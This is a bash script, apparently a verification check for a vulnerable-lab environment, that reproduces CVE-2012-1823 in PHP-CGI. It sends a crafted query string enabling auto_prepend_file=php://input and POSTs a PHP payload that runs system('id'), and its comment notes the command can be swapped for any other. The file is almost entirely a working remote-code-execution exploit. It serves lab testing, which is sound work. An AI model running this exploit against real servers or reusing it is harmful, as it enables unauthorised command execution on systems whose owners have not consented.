#!/usr/bin/env bash
#
# Ground-truth verification for the php_cgi_cve_2012_1823 native vuln role.
#
# CONVENTION (every deploy_native role ships one of these):
#   Usage:  verify.sh <target_host> [port] [path]
#   Runs the role's ground-truth exploit against a deployed target and greps the
#   response for the vuln's success signal.
#   Exit 0 = exploit reproduced (PASS)   ·   Exit 1 = signal not found (FAIL)
#   Prints one PASS/FAIL summary line (parseable) + evidence.
#
# This vuln: PHP 5.4.1 php-cgi (CVE-2012-1823) — argument injection in the CGI SAPI. A query
# string with no literal '=' is parsed by php-cgi as command-line arguments, letting us pass
# `-d allow_url_include=on -d auto_prepend_file=php://input` so the POST body runs as PHP.
# Signal: `uid=` (from `id`).
set -uo pipefail

ROLE="php_cgi_cve_2012_1823"
HOST="${1:?usage: verify.sh <target_host> [port] [path]}"
PORT="${2:-8080}"
PATH_="${3:-/index.php}"
SIGNAL='uid='

# No literal '=' in the query string (uses %3d, '+' word separators) so php-cgi treats it as
# argv. The POST body is the injected PHP. `system("id")` is the command; change it to run
# something else.
QUERY='-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input'
BODY='<?php system("id"); ?>'

URL="http://${HOST}:${PORT}${PATH_}?${QUERY}"
OUT="$(curl -s --max-time 25 -X POST "$URL" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "$BODY" 2>/dev/null)"

if grep -q "$SIGNAL" <<<"$OUT"; then
  echo "PASS  ${ROLE}  ${HOST}:${PORT}  (signal: ${SIGNAL})"
  grep -o 'uid=[^ <]*' <<<"$OUT" | head -1
  exit 0
else
  echo "FAIL  ${ROLE}  ${HOST}:${PORT}  (signal '${SIGNAL}' not found)"
  echo "---- response (first 300 chars) ----"
  printf '%s\n' "${OUT:0:300}"
  exit 1
fi
